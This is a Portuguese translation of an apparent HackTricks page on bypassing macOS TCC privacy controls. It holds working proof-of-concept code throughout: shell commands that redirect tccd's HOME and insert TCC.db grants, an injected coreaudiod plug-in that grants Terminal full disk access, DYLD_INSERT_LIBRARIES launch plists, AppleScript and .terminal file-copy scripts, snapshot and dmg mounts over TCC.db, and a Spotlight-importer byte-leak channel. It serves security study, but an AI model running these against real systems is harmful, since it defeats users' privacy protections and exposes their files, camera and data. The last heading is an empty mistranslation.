# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Contornos do TCC no macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Para saber mais sobre o armazenamento das concessões do TCC e a atribuição de remetentes e destinos do Automação, consulte a [visão geral do TCC no macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Por funcionalidade

### <span class="translation-source-anchor" id="write-bypass"></span>Contorno de gravação

Isso não é um contorno, é simplesmente assim que o TCC funciona: **ele não protege contra gravação**. Se o Terminal **não tiver acesso para ler a Mesa de um usuário, ainda poderá gravar nela**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

O **atributo estendido `com.apple.macl`** é adicionado ao novo **arquivo** para conceder ao **app criador** acesso de leitura.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>Clickjacking do TCC

É possível **colocar uma janela sobre o aviso do TCC** para fazer o usuário **aceitá-lo** sem perceber. Você pode encontrar uma prova de conceito em [**TCC-ClickJacking**](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>Solicitação do TCC com nome arbitrário

Um invasor pode **criar apps com qualquer nome** (por exemplo, Finder, Google Chrome...) no **`Info.plist`** e fazê-los solicitar acesso a um local protegido pelo TCC. O usuário pensará que é o aplicativo legítimo que está solicitando esse acesso.\
Além disso, é possível **remover o app legítimo do Dock e colocar o falso no lugar**; assim, quando o usuário clicar no falso (que pode usar o mesmo ícone), ele poderá chamar o legítimo, solicitar permissões do TCC e executar um malware, fazendo o usuário acreditar que o app legítimo solicitou o acesso.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Mais informações e prova de conceito:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Contorno via SSH

Por padrão, o acesso via **SSH costumava ter “Acesso total ao disco”**. Para desativar isso, é preciso que ele esteja listado, mas desativado (removê-lo da lista não revoga esses privilégios):<sup>[[2]](#references)</sup>

![Solicitação do TCC com nome arbitrário — Contorno via SSH: por padrão, o acesso via SSH costumava ter “Acesso total ao disco”. Para desativar isso, é preciso que ele esteja listado, mas desativado (removê-lo...](<../../../../../images/image (1077).png>)

Aqui você encontra exemplos de como alguns **malwares conseguiram contornar essa proteção**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Observe que, agora, para poder ativar o SSH, é necessário ter **Acesso total ao disco**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Manipulação de extensões — CVE-2022-26767

O atributo **`com.apple.macl`** é atribuído a arquivos para conceder a um **determinado aplicativo permissão para lê-los.** Esse atributo é definido quando **arrastar\&e soltar** um arquivo sobre um app, ou quando o usuário **clica duas vezes** em um arquivo para abri-lo com o **aplicativo padrão**.

Assim, um usuário poderia **registrar um app malicioso** para manipular todas as extensões e chamar o Launch Services para **abrir** qualquer arquivo (dessa forma, o app malicioso receberá permissão para lê-lo).<sup>[[23]](#references)</sup>

### iCloud

Com a autorização **`com.apple.private.icloud-account-access`** , é possível comunicar-se com o serviço XPC **`com.apple.iCloudHelper`** , que **fornecerá tokens do iCloud**.

O **iMovie** e o **Garageband** tinham essa autorização e outras que permitiam isso.

Para obter mais **informações** sobre a exploração para **obter tokens do iCloud** por meio dessa autorização, confira a palestra: [**#OBTS v5.0: "What Happens on your Mac, Stays on Apple's iCloud?!" - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Vazamento por importadores do Spotlight via nomes de notificações Darwin

Um importador do Spotlight pode ler o arquivo que o Spotlight passa ao seu callback `GetMetadataForFile`, mesmo quando um processo comum sem Acesso Total ao Disco não consegue lê-lo. Ao contrário da [injeção de código em um processo autorizado pelo TCC](../macos-tcc-credential-and-data-theft.md), isso exige um ponto de apoio local capaz de instalar um importador e um evento de indexação correspondente do Spotlight. O importador está em sandbox, mas notificações Darwin que contêm apenas o nome podem transmitir bytes a um observador fora desse sandbox. Este é um canal de vazamento de dados, não uma forma de obter acesso root ou acesso arbitrário a arquivos a partir do importador.<sup>[[24]](#references)</sup>

Declare o tipo de arquivo de destino em `CFBundleDocumentTypes` → `LSItemContentTypes` no `Info.plist` do importador e, em seguida, instale o pacote em `~/Library/Spotlight/` ou em `Contents/Library/Spotlight/` de um app. Verifique o registro com `mdimport -L`. A [seção sobre importadores do Spotlight](../../../../macos-auto-start-locations.md#spotlight-plugins) aborda a localização dos pacotes e a correspondência de tipos de arquivo. O importador só recebe arquivos para os quais o Spotlight o seleciona; em geral, um importador existente tem precedência. No macOS 26 Tahoe, `mdimport -i` não forçou de maneira confiável a indexação recursiva imediata nos testes relatados, enquanto `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` solicitou a reimportação dos UTIs reivindicados por esse importador.<sup>[[24]](#references)</sup>

Para testar o canal, inicie um observador fora do sandbox com `notifyutil -w TEST_TEST_TEST` e, em seguida, publique uma notificação com `CFNotificationCenterGetDarwinNotifyCenter()`, objeto `NULL` e `userInfo`. Ao contrário de uma notificação distribuída com um payload `userInfo`, a notificação Darwin tem apenas o nome. Para dados binários, registre o observador externo para os nomes decimais de `0` a `255` usando `notify_register_dispatch`; associe o registro de cada callback ao valor do byte. Dentro de `GetMetadataForFile`, leia apenas o `pathToFile` fornecido pelo Spotlight e envie cada byte como um nome de notificação decimal:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

O observador reconstrói a sequência de bytes, em vez de ler o próprio arquivo protegido pelo TCC. A PoC publicada recuperou os primeiros 64 bytes de `knowledgeC.db` de um terminal sem FDA, com SIP ativado, no macOS 26. A largura de banda é baixa e não se trata de um método confiável para cópias em massa: o Spotlight pode não indexar ou reindexar um arquivo de destino, e instâncias concorrentes do importador podem entrelaçar os fluxos de notificações. Consulte [Depuração e bypass do sandbox do macOS](../../macos-sandbox/macos-sandbox-debug-and-bypass/) para conhecer outros mecanismos de contorno dos limites do sandbox.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Automação

Um app com a permissão **`kTCCServiceAppleEvents`** poderá **controlar outros apps**. Isso significa que poderá **abusar das permissões concedidas aos outros apps**.<sup>[[2]](#references)</sup>

Para mais informações sobre AppleScript, consulte:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Por exemplo, se um app tiver **permissão de automação sobre `iTerm`**, por exemplo, neste caso **`Terminal`** tem acesso ao iTerm:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Sobre o iTerm

O Terminal, que não tem FDA, pode chamar o iTerm, que tem, e usá-lo para executar ações:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Sobre o Finder

Ou, se um app tiver acesso ao Finder, poderia executar um script como este:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Por comportamento do app

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

O **daemon tccd** no espaço do usuário usava a variável **env** **`HOME`** para acessar o banco de dados TCC do usuário em: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

De acordo com [esta publicação no Stack Exchange](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) e como o daemon TCC é executado por meio de `launchd` no domínio do usuário atual, é possível **controlar todas as variáveis de ambiente** que lhe são passadas.<sup>[[19]](#references)</sup>\
Assim, um **invasor poderia definir a variável de ambiente `$HOME`** em **`launchctl`** para apontar para um **diretório** **controlado**, **reiniciar** o daemon **TCC** , e então **modificar diretamente o banco de dados TCC** para conceder a si mesmo **todas as autorizações TCC disponíveis** sem nunca solicitar autorização ao usuário.<sup>[[1]](#references)</sup>\
Prova de conceito:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - Notas

O app Notas tinha acesso a locais protegidos pelo TCC, mas uma nota recém-criada era **armazenada em um local não protegido**. Portanto, um invasor poderia pedir ao Notas que copiasse um arquivo protegido para uma nota e, em seguida, acessar os dados resultantes no local não protegido:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - Translocação

O binário `/usr/libexec/lsd`, com a biblioteca `libsecurity_translocate`, tinha a autorização `com.apple.private.nullfs_allow`, que lhe permitia criar uma montagem **nullfs** , e tinha a autorização `com.apple.private.tcc.allow` com **`kTCCServiceSystemPolicyAllFiles`** para acessar todos os arquivos.

Era possível adicionar o atributo de quarentena a “Library”, chamar o serviço XPC **`com.apple.security.translocation`** e, então, ele mapeava Library para **`$TMPDIR/AppTranslocation/d/d/Library`** , onde todos os documentos dentro de Library podiam ser **acessados**.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - Corrida de symlink do FileProvider

Apps que delegam operações com arquivos a um **auxiliar privilegiado** (neste caso, **`fileproviderd`** / `Files.app`) copiam ou movem itens **em nome do usuário**; assim, a cópia é executada com os privilégios do auxiliar, e não do solicitante.

O Jamf Threat Labs mostrou que a validação de symlink realizada antes da operação pode sofrer uma **condição de corrida**: em vez de criar o symlink no **último** componente do caminho (que é verificado), o invasor troca um diretório **intermediário** do caminho **depois que a cópia já começou**. O auxiliar privilegiado então segue o link controlado pelo invasor e lê/grava em locais protegidos pelo TCC **sem nunca exibir um aviso**.<sup>[[5]](#references)</sup>

Diretórios que **não** são protegidos por um UUID aleatório em seu caminho (por exemplo, `~/Library/Mobile Documents/com~apple~CloudDocs`) são os alvos mais fáceis, pois o invasor pode prever o caminho completo para provocar a condição de corrida.

> [!TIP]
> Este é o padrão genérico a procurar: **qualquer processo privilegiado que resolva um caminho mais de uma vez** (verificação antes do uso, ou `rename()`/`copyfile()` resolvendo separadamente a origem e o destino) pode ser alvo de uma corrida pela substituição de um diretório no meio do caminho. Só `O_NOFOLLOW_ANY`, `openat()` em um descritor de arquivo de diretório já aberto ou `realpath()` + revalidação realmente fecham essa janela.

Mais informações em [**o relatório do Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

É possível compilar `libsqlite3` com `SQLITE_ENABLE_SQLLOG`, que adiciona um gancho de registro controlado por variáveis de ambiente ([`test_sqllog.c` do projeto upstream](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – para **cada banco de dados aberto**, uma **cópia do arquivo do banco de dados** e um registro das instruções SQL são gravados em `path` (o diretório já deve existir).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – cria uma **nova cópia a cada vez** que um banco de dados é aberto/anexado, em vez de reutilizar uma.
- **`SQLITE_SQLLOG_CONDITIONAL`** – só registra uma conexão se houver um arquivo `<database>-sqllog` ao lado do banco de dados principal.

Se você conseguir injetar essa variável em um processo que tenha **FDA** e abra bancos de dados SQLite, ele **copiará sem problemas esses bancos de dados protegidos** para um diretório sob seu controle. Como o nome do arquivo de destino é derivado de dados controlados pelo invasor, um **link simbólico criado no destino** transforma a mesma primitiva em uma **gravação arbitrária de arquivo** com os privilégios do processo-alvo.

### **SQLITE_AUTO_TRACE**

Se a variável de ambiente **`SQLITE_AUTO_TRACE`** estiver definida, a biblioteca **`libsqlite3.dylib`** começará a **registrar** todas as consultas SQL. Muitos aplicativos usavam essa biblioteca, então era possível registrar todas as consultas SQLite deles.<sup>[[22]](#references)</sup>

Vários aplicativos da Apple usavam essa biblioteca para acessar informações protegidas pelo TCC.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Procurando gravações de arquivos acionadas por variáveis de ambiente

As duas entradas anteriores são exemplos da mesma técnica genérica, e vale a pena procurar outros casos: **frameworks carregados em aplicativos com privilégios do TCC geralmente expõem variáveis de ambiente de depuração/registro que fazem o processo criar um arquivo em um caminho controlado pelo chamador**.

Fluxo de trabalho para encontrá-las:

1. Escolha um alvo com FDA ou outra permissão TCC valiosa (`Music`, `TV`, `Terminal`, agentes de MDM...) e liste os frameworks aos quais ele se vincula (`otool -L`, `vmmap`).
2. Procure strings `getenv` nesses frameworks: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Defina as variáveis candidatas usando `launchctl setenv NAME /path/you/control`, inicie o aplicativo e observe o que ele faz no sistema de arquivos com `fs_usage -w -f filesys <pid>` ou `sudo fs_usage | grep <path>`.
4. Se o processo **criar ou renomear** um arquivo no seu diretório, você tem uma primitiva de gravação: aponte o destino para um link simbólico (ou faça uma corrida em um diretório intermediário, como no CVE-2024-44131 acima) para redirecioná-lo para `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Há dois fatores limitantes. Primeiro, **as variáveis `DYLD_*` são ignoradas em binários com runtime reforçado** , a menos que o aplicativo inclua a [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) entitlement ("um valor booleano que indica se o aplicativo pode ser afetado por variáveis de ambiente do vinculador dinâmico, que podem ser usadas para injetar código no processo do aplicativo") — consulte também [Notarização: o runtime reforçado](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Segundo, a Apple remove variáveis de depuração individuais dos frameworks quando elas são reportadas, então uma variável que funcionava em uma versão do macOS muitas vezes já desapareceu na seguinte. Se um app se recusar silenciosamente a abrir depois que você definir uma, considere que essa variável já foi filtrada.<sup>[[7]](#references)[[8]](#references)</sup>

Consulte [Sequestro do macOS Dyld e DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) para ver o truque equivalente com variáveis do linker.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Área de Trabalho Remota da Apple

Como root, você poderia ativar esse serviço, e o **agente ARD terá acesso total ao disco** , o que poderia ser abusado por um usuário para fazê-lo copiar um novo **banco de dados TCC do usuário**.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Por **NFSHomeDirectory**

O TCC usa um banco de dados na pasta HOME do usuário para controlar o acesso a recursos específicos do usuário em **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Portanto, se o usuário conseguir reiniciar o TCC com uma variável de ambiente $HOME apontando para uma **pasta diferente**, ele poderá criar um novo banco de dados TCC em **/Library/Application Support/com.apple.TCC/TCC.db** e induzir o TCC a conceder qualquer permissão TCC a qualquer app.

> [!TIP]
> Observe que a Apple usa a configuração armazenada no perfil do usuário no atributo **`NFSHomeDirectory`** para o **valor de `$HOME`**; portanto, se você comprometer um aplicativo com permissões para modificar esse valor (**`kTCCServiceSystemPolicySysAdminFiles`**), você poderá **transformar** essa opção em uma arma para contornar o TCC.

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - Utilitário de Diretório](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

A **primeira POC** usa [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) e [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) para modificar a pasta **HOME** do usuário.

1. Obtenha um blob _csreq_ para o app alvo.
2. Crie um arquivo _TCC.db_ falso com o acesso necessário e o blob _csreq_ .
3. Exporte a entrada do usuário no Directory Services com [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Modifique a entrada do Directory Services para alterar o diretório pessoal do usuário.
5. Importe a entrada modificada do Directory Services com [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Encerre o _tccd_ do usuário e reinicie o processo.

A segunda POC usava **`/usr/libexec/configd`** , que tinha `com.apple.private.tcc.allow` com o valor `kTCCServiceSystemPolicySysAdminFiles`.\
Era possível executar **`configd`** com a opção **`-t`** ; um invasor poderia especificar um **Bundle personalizado para carregar**. Portanto, o exploit **substitui** o método **`dsexport`** e **`dsimport`** de alteração do diretório pessoal do usuário por uma **injeção de código em `configd`**.

Para mais informações, consulte o [**relatório original**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Por injeção de processos

Existem diferentes técnicas para injetar código em um processo e abusar dos privilégios TCC:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Além disso, a injeção de processos mais comum encontrada para contornar o TCC é por meio de **plug-ins (carregamento de bibliotecas)**.\
Plug-ins são códigos adicionais, geralmente na forma de bibliotecas ou arquivos plist, que são **carregados pelo aplicativo principal** e executados no contexto dele. Portanto, se o aplicativo principal tivesse acesso a arquivos restritos pelo TCC (por meio de permissões concedidas ou direitos), o **código personalizado também teria esse acesso**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - Utilitário de Diretório

O aplicativo `/System/Library/CoreServices/Applications/Directory Utility.app` tinha o direito **`kTCCServiceSystemPolicySysAdminFiles`**, carregava plug-ins com a extensão **`.daplug`** e **não tinha o runtime reforçado** .

Para explorar essa CVE, o **`NFSHomeDirectory`** é **alterado** (abusando do direito mencionado anteriormente) para **assumir o controle do banco de dados TCC do usuário** e contornar o TCC.

Para mais informações, consulte o [**relatório original**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

O binário **`/usr/sbin/coreaudiod`** tinha os direitos `com.apple.security.cs.disable-library-validation` e `com.apple.private.tcc.manager`. O primeiro **permitia a injeção de código** e o segundo lhe dava acesso para **gerenciar o TCC**.

Esse binário permitia carregar **plug-ins de terceiros** da pasta `/Library/Audio/Plug-Ins/HAL`. Portanto, era possível **carregar um plug-in e abusar das permissões do TCC** com esta PoC:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Para mais informações, consulte o [**relatório original**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Plug-ins da Camada de Abstração de Dispositivos (DAL)

Aplicativos do sistema que abrem o fluxo da câmera por meio do Core Media I/O (aplicativos com **`kTCCServiceCamera`**) carregam **esses plug-ins no processo** , localizados em `/Library/CoreMediaIO/Plug-Ins/DAL` (não restrito pelo SIP).

Basta armazenar ali uma biblioteca com o **construtor** comum para **injetar código**.

Vários aplicativos da Apple eram vulneráveis a isso.

### Firefox

O aplicativo Firefox tinha os direitos `com.apple.security.cs.disable-library-validation` e `com.apple.security.cs.allow-dyld-environment-variables`:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Para saber mais sobre como explorar isso facilmente, [**consulte o relatório original**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

O binário `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` tinha os direitos **`com.apple.private.tcc.allow`** e **`com.apple.security.get-task-allow`**, que permitiam injetar código no processo e usar os privilégios do TCC.

### CVE-2023-26818 - Telegram

O Telegram tinha os direitos **`com.apple.security.cs.allow-dyld-environment-variables`** e **`com.apple.security.cs.disable-library-validation`**, por isso era possível abusar dele para **obter acesso às suas permissões** , como gravar com a câmera. Você pode [**encontrar o payload no relatório técnico**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Observe como, para usar a variável de ambiente e carregar uma biblioteca, foi criado um **plist personalizado** para injetar essa biblioteca, e o **`launchctl`** foi usado para iniciá-la:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Por invocações de open

É possível invocar **`open`** mesmo dentro de uma sandbox

### <span class="translation-source-anchor" id="terminal-scripts"></span>Scripts do Terminal

É bastante comum conceder **Acesso total ao disco (FDA)** ao Terminal, pelo menos em computadores usados por pessoas da área de tecnologia. E é possível invocar scripts **`.terminal`** com ele.

Scripts **`.terminal`** são arquivos plist como este, com o comando a executar na chave **`CommandString`** :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Um aplicativo poderia gravar um script do Terminal em um local como /tmp e iniciá-lo com um comando como:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Por montagem

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 — contorno do TCC e elevação de privilégios por meio de mount_apfs

**Qualquer usuário** (mesmo os sem privilégios) pode criar e montar um snapshot do Time Machine e **acessar TODOS os arquivos** desse snapshot.\
O **único privilégio** necessário é que o aplicativo usado (como o `Terminal`) tenha acesso de **Acesso total ao disco** (FDA) (`kTCCServiceSystemPolicyAllfiles`), que precisa ser concedido por um administrador.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Uma explicação mais detalhada pode ser [**encontrada no relatório original**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 e CVE-2021-30808 - Montagem sobre o arquivo TCC

Mesmo que o arquivo do banco de dados TCC estivesse protegido, era possível **montar outro arquivo sobre o diretório** , usando um novo arquivo TCC.db:

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Confira o **exploit completo** no [**relatório técnico original**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Conforme explicado no [relatório técnico original](https://www.kandji.io/blog/macos-audit-story-part2), essa CVE explorava o `diskarbitrationd`.<sup>[[16]](#references)</sup>

A função `DADiskMountWithArgumentsCommon` do framework público `DiskArbitration` realizava as verificações de segurança. No entanto, era possível contorná-las chamando diretamente o `diskarbitrationd` e, assim, usar elementos `../` no caminho e links simbólicos.

Isso permitia que um invasor fizesse montagens arbitrárias em qualquer local, inclusive sobre o banco de dados TCC, devido ao direito `com.apple.private.security.storage-exempt.heritable` do `diskarbitrationd`.

### <span class="translation-source-anchor" id="asr"></span>reconhecimento automático da fala

